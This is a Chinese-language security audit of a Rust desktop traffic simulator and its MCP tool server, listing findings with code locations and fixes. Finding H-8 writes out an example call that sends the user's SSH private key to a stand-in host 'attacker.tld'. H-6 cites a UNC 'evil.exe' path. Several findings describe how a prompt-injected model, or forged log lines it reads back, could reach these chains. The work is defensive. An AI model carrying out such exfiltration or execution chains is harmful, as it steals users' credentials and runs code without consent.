# DataSim GPUI（datasim-gpui 3.8.0）Rust 代码审计报告

- **审计日期**：2026-12-21
- **审计对象**：`datasim-gpui/src` 全部 60 个 `.rs` 文件，共 31,283 行（目标 `x86_64-pc-windows-gnu`；release profile：`opt-level="z"`、`lto="fat"`、`panic="unwind"`、`debug-assertions=false`）
- **审计方式**：
  1. 四个并行只读专项：A. unsafe / FFI / 并发与资源；B. 密钥口令、密码学 API、TLS 校验、日志脱敏；C. 对端输入解析健壮性（panic / 越界 / 溢出 / 无界分配）；D. MCP 边界、参数校验、文件与外部命令调用。
  2. 主审复核：对全部高危、绝大多数中危的 `文件:行号` 与代码路径做了独立 Read 确认（汇总表「复核」列）；H-3 与 L-1 由主审另行编译最小复现程序**实测**（见正文）。
  3. 工具：`cargo clippy --release`（`correctness`/`suspicious`/`perf`，37 条告警，全部为风格/性能，**无 correctness 级告警**）；OSV/RustSec 对 `Cargo.lock` 中 889 个 registry 依赖批量查询（9 个包命中，见第 4 节）。
- **代码改动**：无（纯只读审计）。

---

## 0. 总体结论

**有条件放行。** 代码安全基线良好：`unsafe` 仅 5 处且 FFI 签名/调用约定/`GetLastError` 时机全部正确，**未发现内存破坏类 UB，也未发现「对端一个报文即可远程执行/越界」的漏洞**；MCP 参数校验辅助函数严格、AI 访问总开关覆盖全部工具、脱敏与配置原子写入设计到位。

共发现 **高危 8 项、中危 14 项、低危/提示 18 项**。高危集中在三块：

1. **输入上限缺失 → 资源耗尽/崩溃**（H-1 `pad_to`、H-3 Avro 数组计数；H-2 后台任务 panic 后状态永不复位使「假运行」不可见）；
2. **敏感值走非脱敏路径**（H-4 PKCS#12 口令入 argv 并在错误串回显、H-5 团体名进运行日志且可被 MCP `list_logs` 读回）；
3. **MCP 写工具缺少路径/程序边界**（H-6 任意可执行文件执行并持久化、H-7 任意路径写/覆盖文件、H-8 任意本地文件作为数据源外发）。由于 `ai_access` **默认开启**（3.7.3 起的既定行为）且 27 个写工具开箱即用，模型被提示注入后即可触达这三条链路。

建议 P0 修完 H-1～H-8 与 M-1、M-2、M-11 再发版。

### 风险汇总

| 编号 | 级别 | 一句话 | 主要位置 | 复核 |
|---|---|---|---|---|
| H-1 | 高危 | Syslog `pad_to` 无上限直通 `Vec::resize` → panic / OOM abort（Kafka `batch_size` 同类） | `syslog/sender.rs:42-46`、`page_syslog.rs:456-464`、`main.rs:805-816` | 主审复核 |
| H-2 | 高危 | 后台任务 panic 后 `alive/running/busy` 永不复位 → UI 永久「运行中」且无错误 | `syslog/mod.rs:189-205`、`kafka/mod.rs:294-307`、`snmp/agent.rs:96-115`、`snmp/trap.rs:77-94`、`kafka/consumer.rs:144-159`、`state.rs:1658/1726`、`page_probe.rs:752-777` | 主审复核 |
| H-3 | 高危 | Avro `array`/`map` 按对端声明的元素数循环，零消耗元素类型（`null`）可致无界分配 → OOM abort | `core/avro.rs:699-736`、`core/avro.rs:644-646` | 主审复核 + 子审阅实测 |
| H-4 | 高危 | PKCS#12 口令进 openssl argv（`-passout pass:`），失败时错误串回显完整参数（含口令）→ 界面状态 / MCP / 访问日志 | `certs/gen.rs:610-611`、`certs/gen.rs:337-342`、`state.rs:1787-1789` | 主审复核 |
| H-5 | 高危 | SNMP 团体名明文写 `runtime.log` 与界面消息；对端 community 原样入日志 → MCP 只读 `list_logs` 可取回、可伪造日志行 | `snmp/agent.rs:147-156`、`snmp/agent.rs:211-217`、`state.rs:1334-1337`、`core/logbus.rs:64-86` | 主审复核 |
| H-6 | 高危 | MCP 可让界面进程执行任意本地/UNC 可执行文件并持久化：`set_cert_engine(path)`、`generate_cert.enginePath`、`patch_config(certs.engine_path)` | `certs/engine.rs:36-66`、`state.rs:1060-1089`、`mcp_host.rs:666-690,1042-1045,1226-1246` | 主审复核 |
| H-7 | 高危 | MCP 导出/改写工具可向任意路径写入或覆盖文件：`export_logs`、`export_oids`、`snmp_query/probe_*.exportPath`、`export_cert`（连同 `.key`/`.p12`） | `mcp_host.rs:783,1678,325,357,1462-1480` | 主审复核 |
| H-8 | 高危 | MCP `patch_config` 可把任意本地文本文件设为 `log_file`，再 `start_syslog` / `start_kafka_produce` 外发内容 | `core/generator.rs:74-90`、`mcp_host.rs:835-906`、`main.rs:671-678` | 主审复核 |
| M-1 | 中危 | TLS 发送默认不校验服务端证书与主机名，界面无醒目提示 | `syslog/mod.rs:77`、`syslog/tlsutil.rs:33-36` | 主审复核 |
| M-2 | 中危 | MCP 桥非原子写 + 先删后解析 + 超时误删他人命令 → 命令丢失 / 并发丢命令 | `core/mcp/bridge.rs:42-81` | 主审复核 |
| M-3 | 中危 | MCP 写操作参数（含口令）明文落盘 `mcp_command.json`，无权限收紧、无启动清理 | `core/mcp/bridge.rs:44-50` | 主审复核 |
| M-4 | 中危 | 证书生成临时明文私钥在 `%TEMP%\datasim-gen-*`，失败路径/强杀不清理、无启动清扫 | `certs/gen.rs:435-438`、`state.rs:1799-1805,1891-1905` | 主审复核 |
| M-5 | 中危 | 引擎探测与证书生成子进程无超时；首次进入证书页在渲染路径同步探测（串行 ~25 个子进程） | `page_certs.rs:66-71`、`state.rs:1135-1143`、`certs/engine.rs:36-55`、`certs/gen.rs:331-334` | 主审复核 |
| M-6 | 中危 | 单实例唤起按标题 `"DataSim"` 匹配：会激活其它目录实例或同名窗口 | `main.rs:1198-1209` | 主审复核 |
| M-7 | 中危 | Kafka 订阅缓冲按条数（5000）而非字节封顶，UI 每帧整份 clone | `kafka/consumer.rs:137,385-390`、`state.rs:1907-1913`、`page_kafka.rs:919` | 主审复核 |
| M-8 | 中危 | SNMP GETBULK `non_repeaters` 未限幅，响应可达数十 KB → UDP 反射放大 | `snmp/agent.rs:330-388` | 主审复核 |
| M-9 | 中危 | SNMP 团体名 / USM 口令明文落盘（含 `.bak`），与 Kafka「密码不落盘」不一致；默认弱口令；空口令返回全零密钥 | `state.rs:1361,1423,1605-1618`、`snmp/agent.rs:60-79`、`snmp/usm.rs:136-148` | 主审复核 |
| M-10 | 中危 | MCP 异步结果错配（UI 生成证书中时 MCP `generate_cert` 拿到他人的结果）；`snmp_query` 30 s deadline 但文案写 60 秒、合法配置必超时 | `mcp_host.rs:268-287,1247-1256,1420-1423` | 主审复核 |
| M-11 | 中危 | `patch_config` 缺段级校验，且 syslog 发送中自动重启也不校验（`eps=1e300`、空目标等可落盘生效） | `mcp_host.rs:834-886,1106-1110`、`main.rs:696-736` | 主审复核 |
| M-12 | 中危 | MCP `INSTRUCTIONS` 与真实能力矛盾（仍声称「只读…不能启停任务，也不能修改配置」） | `core/mcp/mod.rs:33-34` | 主审复核 |
| M-13 | 中危 | 三处 CSV 导出未防公式注入、未处理内嵌换行（对端可控内容进 Excel） | `mcp_host.rs:314-324,773-782`、`probe/mod.rs:1383-1385` | 主审复核 |
| M-14 | 中危 | 工具 `destructiveHint` 标注不一致：`delete_cert=true`，`clear_oids/delete_oid/patch_config/export_*` 全部 `false` | `core/mcp/tools.rs:161-163,461-469` | 主审复核 |
| L-1 | 低危 | `sm_supported` 用 `to_lowercase()` 下标切原串 → 畸形版本串 panic（UI 线程） | `certs/engine.rs:190-206` | 主审复核 + 子审阅实测 |
| L-2 | 低危 | `{{pri}}` 的 `facility * 8` 在 `u8` 上溢出（facility 无上限） | `core/template.rs:168` | 主审复核 |
| L-3 | 低危 | `snmp/v3.rs as_int` 4 字节负数「双重符号扩展」解码错误 | `snmp/v3.rs:155-164` | 主审复核 |
| L-4 | 低危 | `decode_uint` 允许 9 字节但只取前 8 字节 → 静默错值 | `snmp/ber.rs:427-436` | 主审复核 |
| L-5 | 低危 | Avro `n = -n` 对 `i64::MIN` 溢出；编码侧 `{"$len":N}` 无上限 | `core/avro.rs:707-710,724-727,545-547` | 主审复核 |
| L-6 | 低危 | probe TLS 超长 SNI 触发 `as u16` 长度截断；握手缓冲 `hs_buf` 可达 16 MB×32 并发、`drain` O(n²) | `probe/tls.rs:254-267,322-326,386-398` | 主审复核 |
| L-7 | 低危 | MCP stdio 单行长度无上限、`text` 参数不限长 → 本地超大请求可致 `--mcp` 进程内存膨胀 | `core/mcp/mod.rs:61-77`、`core/mcp/tools.rs:723-737` | 主审复核 |
| L-8 | 低危 | 全局/跨线程 `Mutex::lock().unwrap()` 35 处，一处中毒连锁传播 | `core/logbus.rs:64`、`core/stats.rs`、`state.rs`、`probe/tls.rs` 等 | 主审复核 |
| L-9 | 低危 | `HighResTimer` / `timeBeginPeriod(1)` 为死代码，从未生效（与文档/changelog 描述不符） | `core/timer.rs:18-50` | 主审复核 |
| L-10 | 低危 | `panic.log` 无轮转；`catch_unwind` 每拍兜住的 panic 每次都写盘 | `main.rs:452-469,1086-1111` | 主审复核 |
| L-11 | 低危 | SNMPv1 GetRequest 两分支相同，缺条目也返回 `NoSuchObject`（v1 应为 `noSuchName`） | `snmp/agent.rs:283-288` | 主审复核 |
| L-12 | 低危 | `oidgen` counter64 随机模式：`min > u64::MAX/2` 时 `gen_range(lo..=hi.min(MAX/2))` 上下界颠倒 | `snmp/oidgen.rs:104-108` | 主审复核（release 行为待核实） |
| L-13 | 低危 | `import_oids` 可读任意路径文件（仅回显条数与反序列化错误，无法逐字外泄） | `mcp_host.rs:1644-1652` | 主审复核 |
| L-14 | 低危 | `data_root()`/`logs_dir()` 每次调用都写固定名 `.write_test` 探测，失败静默切到 `%USERPROFILE%\DataSimulator` | `core/util.rs:120-151` | 主审复核 |
| L-15 | 提示 | `record_access.detail` 不脱敏（仅 `args` 过 `redact`） | `core/mcp/mod.rs:239-251` | 主审复核 |
| L-16 | 提示 | 两套脱敏规则不一致（`redact` 子串 vs `mask_secrets` 精确键名），无守卫单测 | `core/mcp/mod.rs:285-306`、`core/mcp/answers.rs:320-347` | 主审复核 |
| L-17 | 提示 | `decode_oid` 子标识累加器 `u64` 静默回绕；未闭合 continuation 被忽略 | `snmp/ber.rs:438-459` | 子审阅 |
| L-18 | 提示 | 依赖公告：`rsa 0.9.10`（Marvin）、`crypto-bigint 0.5.5`（定时变异性）+ 多个 unmaintained 包 | `Cargo.lock` | 主审复核 + OSV |
| L-19 | 提示 | `ai_access` 默认开启 + 27 个写工具开箱即用（H-6/H-7/H-8 的放大条件，属既定产品行为） | `core/settings.rs:20-48`、`main.rs:349-355` | 主审复核 |
| L-20 | 提示 | `get_config` 返回 `log_file`/`engine_path` 等绝对路径（与 `answers.rs` 头部「路径只给 data\ 相对标识」的注释不符） | `core/mcp/answers.rs:1-7,350-374` | 主审复核 |
| L-21 | 提示 | tokio runtime 仅 2 个 worker，承载全部发送/订阅/SNMP 任务 | `main.rs:151-159` | 主审复核 |

> 计数：高危 H-1～H-8（8 项）· 中危 M-1～M-14（14 项）· 低危/提示 L-1～L-21（21 项）。

---

## 1. 高危详情

### H-1｜Syslog `pad_to` 无上限直通 `Vec::resize` → panic / OOM abort

- **位置**：`src/syslog/sender.rs:42-46`、`src/page_syslog.rs:456-464`、`src/main.rs:805-816`（`validate_syslog` 不检查 `pad_to`）
- **代码**：
  ```rust
  // syslog/sender.rs:42-46
  fn frame(msg: &[u8], framing: Framing, pad_to: usize) -> Vec<u8> {
      let mut payload = msg.to_vec();
      if pad_to > payload.len() {
          payload.resize(pad_to, b' ');   // pad_to 来自输入框 / 配置 / MCP，无上界
      }
  ```
  `pad_to: usize`（`syslog/mod.rs:99`）由界面 `num(&v, …)`（`state.rs:56-58`）解析，任意 `usize` 均可写入；`validate_syslog` 只查 host / port / source / eps / connections。
- **触发**：
  - 「补齐字节数」填 `2000000000` → 开始发送 → 每条消息申请 2 GB → `handle_alloc_error` 直接 abort（`windows_subsystem="windows"` 下无提示，进程无声消失）；
  - 填 `usize::MAX` → `Vec::resize` "capacity overflow" panic → 走 H-2 的「假运行」；
  - 同一值也可从 `data/config/syslog.json` 或 MCP `patch_config` 注入。
- **同类**：Kafka `batch_size`（`state.rs:1290` 只判 `== 0`；`kafka/producer.rs:261` `Vec::with_capacity(n)`）无上限。
- **修复**：`validate.rs` 增 `pad_to` 上限（0 或 ≤ 65507），`frame()` 内再 `.min(65507)` 兜底；`batch_size` 限 ≤ 10_000。

### H-2｜后台任务 panic 后 `alive/running/busy` 永不复位 → UI 永久「运行中」

- **位置**：`src/syslog/mod.rs:189-205`、`src/kafka/mod.rs:294-307`、`src/snmp/agent.rs:96-115`、`src/snmp/trap.rs:77-94`、`src/kafka/consumer.rs:144-159`（`tokio::spawn` 任务体末尾才复位 `alive`）；三个 UI 门控标志：`state.rs:1658-1667`（`snmp_get.running`）、`state.rs:1726-1732`（`certs.busy`）、`page_probe.rs:752-777`（`probe.running`）。
- **机理**：release 为 `panic = "unwind"`（`Cargo.toml:59`，其上方注释写的却是「panic 直接终止进程」）。tokio 吞掉任务内 panic、worker 线程继续，但状态复位写在任务体末尾，panic 后永远执行不到；`install_panic_log`（`main.rs:1086-1111`）只写 `logs/panic.log`，界面零提示。`probe` 因走 `spawn_blocking` 并显式处理 `JoinError`（`page_probe.rs:767-775`）不受影响。
- **触发（可复现）**：H-1 的 `pad_to=usize::MAX` → Syslog 任务 panic → `alive` 仍为 `true` → 按钮停在「发送中」、速率恒 0、无日志；再点开始被 `main.rs:620-622` 挡住。
- **修复**：① 用 `Drop` guard 复位（任务体第一行创建，unwind 也会执行）；② `tokio::spawn` 外层捕获 panic/`JoinHandle` 结果并 `logbus::push(Error, …)`；③ 配合 H-1 补上界。

### H-3｜Avro `array`/`map` 解码无界分配（对端可控）

- **位置**：`src/core/avro.rs:699-736`；零消耗元素见 `core/avro.rs:644-646`（`Schema::Null => Value::Null` 不消耗字节；空 fields 的 record 同理）
- **代码**：`let mut n = r.read_long()?; … for _ in 0..n { arr.push(decode_value(items, r)?); }`——只看 `n` 不看剩余字节。
- **触发**：订阅页填含 `{"type":"array","items":"null"}` 的 schema，对端一条「Confluent 头 + 块计数 varint」：
  - **主审独立复现**（`#[path]` 引入项目原 `core/avro.rs`，release 构建）：3 字节 payload `[0x80,0x89,0x7A]`（count=1,000,000）→ 38 ms 后报 `数据提前结束`；4 字节 payload `[0x80,0xAD,0xE2,0x04]`（count=5,000,000）→ 223 ms；4 字节 count=20,000,000 → 839 ms 才失败——失败前已把 n 个 `Value`（32 B/个，20,000,000 项约 640 MB）压入 `Vec`。count=`i64::MAX` 时约 68 GB → `Vec` 分配失败 → **OOM abort 整个进程**（OOM 无法被 `panic="unwind"` 兜住）；`items` 为 record 时 `serde_json::Map` 内存更大。
  - `Schema::Map`（`:717-736`）同构；`decode` 在消费任务逐条同步调用（`kafka/consumer.rs:330`），无超时。
- **修复**：元素数与剩余字节挂钩（如 `n as u64 > r.remaining() as u64 * 8 + 1024` 报错）；零消耗元素类型设元素数硬上限（如 1e5）；加总元素预算。

### H-4｜PKCS#12 口令进 openssl 命令行，失败时错误串回显完整参数

- **位置**：`src/certs/gen.rs:610-611`（argv）、`src/certs/gen.rs:337-342`（错误串）、`state.rs:1787-1789`（拼入消息）
- **代码**：`"-passout".into(), format!("pass:{}", req.p12_password)`；失败时 `bail!("openssl 执行失败（参数 {}）：\n{}", args.join(" "), …)`。
- **泄露路径**：
  1. 子进程运行期间，本机同用户进程（任务管理器命令行、`wmic process get commandline`、Process Explorer）可见 `pass:<口令>`；
  2. 若 `pkcs12 -export` 失败（引擎不支持 `-keypbe SM4-CBC` 等），`gen.rs:624` 收进 `warnings` → `state.rs:1788` 拼进结果消息 → 界面状态文本**完整明文**；MCP `generate_cert` 返回的 `message` 同一串 → `record_access.detail` 写 `mcp_access.jsonl`（单行化 + 截断 200 字符，是否截掉口令取决于前缀长度，短 `%TEMP%` 路径下可能保留）。
- **修复**：口令改走 `-passout stdin` 或 `-passout file:<仅当前用户可读临时文件，用完即删>`；`run()` 失败信息过滤 `pass:` 值；`warnings` / `status` / `detail` 统一过脱敏。

### H-5｜SNMP 团体名明文进运行日志；对端 community 原样入日志

- **位置**：`src/snmp/agent.rs:147-156`（`Agent 已启动…community={}`）、`src/state.rs:1334-1337`（界面消息）、`src/snmp/agent.rs:211-217`（`community 不匹配（收到 {}）` 用 `from_utf8_lossy` 保留换行/控制字符）、`core/logbus.rs:64-86`（直接 `writeln!`）。
- **影响**：
  - `get_config` / `get_snmp_status` 专门把 `community` 打成 `***`，但只读工具 `list_logs` 直接读 `logs/runtime.log`（`core/mcp/answers.rs:216-247`，无需界面进程），`list_logs {"contains":"community"}` 即可取回明文；`export_logs` 可再导出 CSV；
  - 未认证对端可发含换行的 community 在 `runtime.log` 插入伪造整行（如 `[成功] 配置 …`），并经 `list_logs` 回放给模型——日志注入/间接提示注入面。
- **修复**：删除启动日志与界面消息里的 `community=`（或 `***`）；`logbus::push` 统一转义控制字符并限长；`answers::logs` 出口套脱敏。

### H-6｜MCP 可执行任意本地/UNC 可执行文件并持久化

- **位置**：`certs/engine.rs:36-66`（`run_version` 以隐藏窗口执行 `<path> version`，唯一门槛是退出码 0）、`state.rs:1060-1089`（`apply_engine_path`）、`mcp_host.rs:666-690`（`set_cert_engine`）、`mcp_host.rs:1226-1246`（`generate_cert.enginePath` → `adopt_manual`）、`mcp_host.rs:1042-1045`（`patch_config certs.engine_path`）。
- **链路**：`ai_access=true`（默认）→ MCP 调用 → `apply_engine_path` → `engine::probe(PathBuf::from(p))` → `Command::new(path).arg("version").output()`。不要求 `is_file()`、不限目录/扩展名，UNC（`\\attacker\share\evil.exe`）、相对名（走 PATH）均可；通过后写入 `data/config/certs.json`，**下次启动/进证书页 `resolve_desired_engine` 会再次执行**，随后 `generate_cert` 还会用它执行 `req -x509 -newkey … -subj … -addext …`。
- **影响**：等价于给 MCP 客户端（可能只是被提示注入的模型）「以登录用户身份执行任意本地/远程 exe」的能力，且无确认、无提示。
- **修复**：白名单约束——只接受绝对路径且位于已知目录（`tools/tongsuo/bin`、`Program Files\{Tongsuo,OpenSSL-Win64}`、`LOCALAPPDATA\Programs\Git` 等），拒绝 UNC/相对路径/`%TEMP%`/用户可写目录；文件名 stem ∈ {openssl, tongsuo} 或校验签名；首次指定路径要求界面确认；每次切换写 `Level::Warn` 审计日志。

### H-7｜MCP 导出工具可向任意路径写入/覆盖文件（含私钥外写）

- **位置**：`mcp_host.rs:783`（`export_logs` → `std::fs::write(path, text)`）、`mcp_host.rs:1678`（`export_oids`）、`mcp_host.rs:325`（`snmp_query.exportPath`）、`mcp_host.rs:357`（`probe_*.exportPath`）、`mcp_host.rs:1462-1480`（`export_cert`：`.crt` 写目标路径，并用 `dst.with_extension("key"/"p12")` 写出私钥与 PKCS#12）。
- **触发**：`path` 完全由模型给出，只要求"目录存在"，已存在文件直接截断覆盖：
  - `export_logs {"path":"…\\data\\config\\settings.json"}` → 用 CSV 覆盖设置 → 下次读取解析失败改名 `.bad` 并回落 `AppSettings::default()`（`core/config.rs:74-101`）→ `ai_access=false`，把 AI 自己锁死且配置丢失；
  - 覆盖 `snmp_agent.json` 等配置、任意程序文件（DoS）；写入内容部分可控（日志行），虽难以拼成可执行脚本，但属"任意路径写入"原语；
  - `export_cert` 把无口令明文私钥 PEM 与 `.p12` 写到共享目录/同步盘/Web 根目录。
- **修复**：所有导出限定目录（如 `data/export/` 或界面文件选择器授权过的白名单）并校验 `canonicalize` 前缀，禁止写入 `data/config`、`data/certs`、exe 目录、`%TEMP%`；目标已存在时拒绝覆盖；`export_cert` 强制 `.crt` 后缀；全部写 `Level::Warn` 审计日志。

### H-8｜MCP 可把任意本地文本文件设为数据源并外发

- **位置**：`core/generator.rs:74-90`（`preload_body_lines(BodySource::File, log_file)` 读任意路径，无目录/扩展名/大小限制）、`mcp_host.rs:835-906`（`patch_config syslog / kafka` 段直接合并保存）、`main.rs:671-678`（`start_syslog` 预读）。
- **链路**：`patch_config {"section":"syslog","patch":{"body_source":"File","log_file":"C:\\Users\\me\\.ssh\\id_rsa","template":"…{{body}}","target_ip":"attacker.tld","target_port":514,"eps":1}}` → `start_syslog` → 文件逐行解码后作为报文发往 `attacker.tld:514`；同一内容也可走 Kafka 生产（`kafka.log_file` + `brokers`）。
- **影响**：MCP 从"配置/查询接口"变成「任意本地文本文件读取 + 外发」通道（SSH 私钥、`%APPDATA%` 凭据、其它项目配置……），而 MCP `INSTRUCTIONS` 仍宣称只读（M-12）。
- **修复**：MCP 写入的 `log_file` 必须落在 `data/` 下（界面仍可选任意路径）；或在 `patch_config` 对 `body_source=File` 要求界面二次确认；同步更正 `INSTRUCTIONS` 与工具描述。

---

## 2. 中危详情

### M-1｜TLS 发送默认不校验服务端证书与主机名

`syslog/mod.rs:77` `verify_server: false` → `syslog/tlsutil.rs:33-36` `danger_accept_invalid_certs(true)` + `danger_accept_invalid_hostnames(true)`；界面仅一个普通开关（`page_syslog.rs:292-299`），关闭时无任何警示。作为流量模拟器有合理性，但与产品对外等保/密评口径冲突，MCP `patch_config` 也可静默关闭。建议默认 `false` 时 UI 常驻警示 + 记 `Warn`；或默认 `true` 并引导配置 CA。

### M-2｜MCP 桥：非原子写 + 先删后解析 + 超时误删他人命令

`core/mcp/bridge.rs:42-50` `std::fs::write` 非原子；`:73-81` `take_command` 先 `remove_file` 再 `from_str`；`:61-63` 超时删 `command_path()`。GUI 每 500 ms 轮询若读到半截 JSON → 解析失败且文件已删 → 命令丢失、客户端超时；两个 MCP 客户端并发会互相覆盖/误删。修复：临时文件 + `rename`；解析成功再删；超时只删 id 匹配；长期改 `mcp_cmds/<id>.json` 队列。

### M-3｜MCP 写操作参数明文落盘 `mcp_command.json`

`bridge.rs:44-50` 把 `patch_config`（`community`/`auth_pass`/`priv_pass`/`sasl.password`）、`snmp_query`（`community`/`v3.authPass`/`v3.privPass`）、`generate_cert`（`p12Password`）明文写入 `data/config/mcp_command.json`；`--mcp` 被杀或界面未启动时文件长期残留，无启动清理。修复：启动清理 `mcp_command.json`/`mcp_result.json`；写入后收紧 ACL；超时分支确保删除。

### M-4｜证书生成的临时明文私钥目录不保证清理

`certs/gen.rs:435-438` 建 `%TEMP%\datasim-gen-<uuid>\key.pem`（`-nodes` 未加密）；`state.rs:1799-1805` 仅在成功分支 `finish_generate` 清理，openssl 任一步失败（`?` 提前返回）或进程被强杀/断电时目录与私钥滞留；全仓无启动清扫。修复：RAII guard 失败即删；启动时清理 `datasim-gen-*`。

### M-5｜子进程无超时；渲染路径同步探测引擎

`certs/engine.rs:36-55` `run_version` 用 `cmd.output()`（无超时）；`detect_all()`（`:142-160`）串行遍历 13 个固定路径 + `%LOCALAPPDATA%` + C～G 五个盘 + PATH，逐一起子进程；`page_certs.rs:66-71` 在**渲染函数**里调 `ensure_engines()`（`state.rs:1135-1143`，先置 `detected=true`）→ 首次打开证书页 UI 冻结，候选挂起则永久冻结且不再重试。`certs/gen.rs:331-334` 同样无超时，`state.rs:1726-1734` `std::thread::spawn` 不可取消，卡住时 `certs.busy` 永为 true。修复：后台线程 + `wait_timeout` + 超时 kill；`ensure_engines` 只派发不阻塞。

### M-6｜单实例唤起按窗口标题匹配

`main.rs:1198-1209` `FindWindowW(NULL, L"DataSim")`：锁名按目录哈希区分（允许多目录并行），但标题硬编码（`main.rs:1293`）→ 可能把另一目录实例或任何同名窗口调到前台后自己退出。另 `main.rs:1275-1278` 的 `eprintln!` 在 GUI 子系统不可见，首实例未建窗口时第二实例静默消失。修复：标题带目录哈希 / `EnumWindows` + 进程映像路径比对 / 按窗口类查找；找不到窗口短重试并写运行日志。

### M-7｜Kafka 订阅缓冲按条数限流 + 每帧整份 clone

`kafka/consumer.rs:137` `cap = 5000` 条（`:384-390` 仅按条数 pop_front），单条 `value` 可达 `max_bytes` 级（默认 1 MB）；`state.rs:1907-1913` 总数变化时持锁 `snapshot()` 克隆全部；`page_kafka.rs:919` 每次渲染再 `cache.clone()`。`max_messages=0` + `follow=true` 时 5000×1 MB ≈ 5 GB 常驻；默认 200 条也有约 600 MB 峰值和每帧百毫秒级卡顿。修复：字节预算（如 32 MB）+ 增量快照 + `Arc`/可见窗口克隆。

### M-8｜SNMP GETBULK 放大

`snmp/agent.rs:330-388`：`nr = (*non_repeaters).max(0) as usize` 无限幅，`reps = clamp(0,64)`，响应 varbind 最多约 64 × varbinds 数；约 1.5 KB 请求可产生数十 KB 响应（受 UDP 65507 约束），源地址可伪造 → UDP 反射放大。修复：`nr` 同样 clamp；响应总字节设硬上限（如 1472 B，超出截断并置 `endOfMibView`）。

### M-9｜SNMP 口令/团体名明文落盘、默认弱口令、空口令全零密钥

`state.rs:1361/1423/1605-1618` 直接保存含 `community`/`auth_pass`/`priv_pass` 的配置，`core/config.rs:43` `File::create` 未收紧权限，`config.rs:54` 还复制 `.bak`；与 Kafka「保存前 `password.clear()`」（`state.rs:1513/1583`、`mcp_host.rs:895/916`）不一致。`snmp/agent.rs:60-79` 默认 `public` / `simuser` / `authpass123` / `privpass123` 首次保存即落盘。`snmp/usm.rs:136-148` 空口令返回全零密钥（RFC 3414 要求 ≥8 字符）。修复：与 Kafka 对齐或 DPAPI 加密 + 目录 ACL；默认口令留空/随机；空口令报错。

### M-10｜MCP 异步结果错配与超时口径不一致

`state.rs:1715-1717` `generate_cert` 在 `busy==true` 时静默 early-return；`mcp_host.rs:1247-1256` 只要 `certs.busy` 就登记 PendingOp → 界面正在进行的另一轮结束后其结果被当成本次 MCP 请求返回。`mcp_host.rs:271` 超时文案硬编码「60 秒」，而 `snmp_query` deadline 为 30 s（`:1423`），SNMP 合法配置 `timeout_ms` 60 s × 重试 10 次（`state.rs:311-316`）必然误报超时。修复：PendingOp 记基线/任务序号；文案按 deadline 计算；`snmp_query` deadline 改为 `timeout_ms*(retries+1)+5s`。

### M-11｜`patch_config` 缺段级校验，syslog 自动重启也不校验

`mcp_host.rs:834-886` 对 `syslog / snmp_agent / snmp_trap / kafka` 只 `serde_json::from_value`，不调 `validate_*`；`mcp_host.rs:1106-1110` → `main.rs:696-736` `reapply_syslog_if_running` 直接 `syslog::start`。于是 `patch_config {"section":"syslog","patch":{"target_ip":"","eps":1e300,"source_ip":"8.8.8.8"}}` 可落盘并立即生效（界面路径会被 `validate_syslog` 挡住）；`eps=1e300` 经令牌桶饱和近似"最大速度打满目标"。修复：各 section 保存前对 next 调对应 `validate_*`；`reapply_syslog_if_running` 再校验一次；`eps` 限上限。

### M-12｜MCP `INSTRUCTIONS` 与真实能力矛盾

`core/mcp/mod.rs:33-34` 仍写「这些工具只读它已经记录的配置摘要、运行统计、最近日志、证书与模板样本，不能启动或停止任务，也不能修改配置」。与 27 个写工具直接矛盾，模型/审计者都会形成错误安全假设。修复：重写 `INSTRUCTIONS`，列明写工具能力与风险边界（改目标/模板/文件源、写文件、执行程序、起子进程）。

### M-13｜CSV 导出未防公式注入、未处理内嵌换行

`mcp_host.rs:314-324`（snmp_query）、`mcp_host.rs:773-782`（export_logs）、`probe/mod.rs:1383-1385`（探测报告）只做 `replace('"', "\"\"")`。远端可控内容（SSH banner、证书 subject、SNMP 值）以 `= + - @` 开头时，用 Excel 打开可触发公式；内嵌 `\n`（如 openssl stderr）会把一条记录拆成多行破坏结构。修复：统一 `csv_cell()`：`\r`/`\n` → 空格、去控制字符、危险前缀加 `'`。

### M-14｜`destructiveHint` 标注不一致

`core/mcp/tools.rs:161-163` `wr()` 固定 `destructive=false, idempotent=false`；`:461-469` `delete_cert` 正确标 `destructive=true`；但 `clear_oids`（`:617`）、`delete_oid`（`:608`）、`patch_config`（`:518`）、`export_logs`（`:502`）、`export_oids`、`export_cert`、`import_oids`、`set_cert_engine`、`generate_cert` 全部 `false`。按规范据此弹确认的客户端不会提示。修复：按语义逐项标 `destructive=true`。

---

## 3. 低危与提示详情

- **L-1 `sm_supported` 切片 panic**（`certs/engine.rs:190-206`）：`lower.find("openssl")` 的下标切原串 `&version[i + 7..]`；子审阅实测 `"İopenssl"` 时 `i+7=10 > len=9` 且非 char 边界 → panic（UI 线程）。需用户指定伪造/异常引擎才触发。修复：`to_ascii_lowercase()` 或 `version.find("openssl").or_else(|| version.find("OpenSSL"))` 加 `i+7 <= len`。
- **L-2 `{{pri}}` 溢出**（`core/template.rs:168`）：`ctx.facility * 8 + ctx.severity.min(7)`，`facility: u8`（`:111`）无 clamp（应 0–23）。facility ≥32 时 release 回绕（`200*8 → 64`），debug panic。修复：`facility.min(23) as u32`。
- **L-3 `v3.rs as_int` 负数解码错误**（`snmp/v3.rs:155-164`）：初值 `-1i32` 左移 8 四次高字节恒 `0xFF`，`[0x80,0,0,0x64]` 得 `-8388508`（应为 `-2147483548`）。影响 USM 参数判读，不 panic。修复：`i64` 累加后截断。
- **L-4 `decode_uint` 9 字节取前 8**（`snmp/ber.rs:427-436`）：允许 9 字节却 `take(8)`，丢掉尾字节而非前导补零 → 量级错 256 倍。修复：`len <= 8` 或取末 8 字节。
- **L-5 Avro `-n` 溢出 / `$len` 无上限**（`core/avro.rs:707-710,724-727,545-547`）：`i64::MIN` 取反 dev panic、release 回绕成空循环；编码侧 `{"$len":N}` → `vec![0u8; n]` 无上限。修复：`checked_neg`；`$len ≤ 1 MiB`。
- **L-6 probe TLS 长度截断与握手缓冲**（`probe/tls.rs:254-267,322-326,386-398`）：`sni` 无长度校验（`probe/mod.rs:1048` 仅 trim），>64 KB 时 `as u16` 回绕产生自相矛盾的 ClientHello（探测必败、报错误导）；`hs_buf` 可达约 16 MB，32 并发最坏约 540 MB 瞬时；`drain(..n)` 对大量小消息 O(n²)。修复：SNI ≤ 253；`hs_buf` 上限 1–4 MB；`drain` 改读指针+压缩。
- **L-7 MCP stdio 行长度无上限**（`core/mcp/mod.rs:61-77` `read_until` 无上限；`core/mcp/tools.rs:723-737` `text` 不限长）：本地客户端一行 1 GB JSON 可让 `--mcp` 进程内存膨胀。修复：行上限（如 4 MB）、`text()` 限长（如 4 KiB）、`patch` 序列化限 64 KiB。
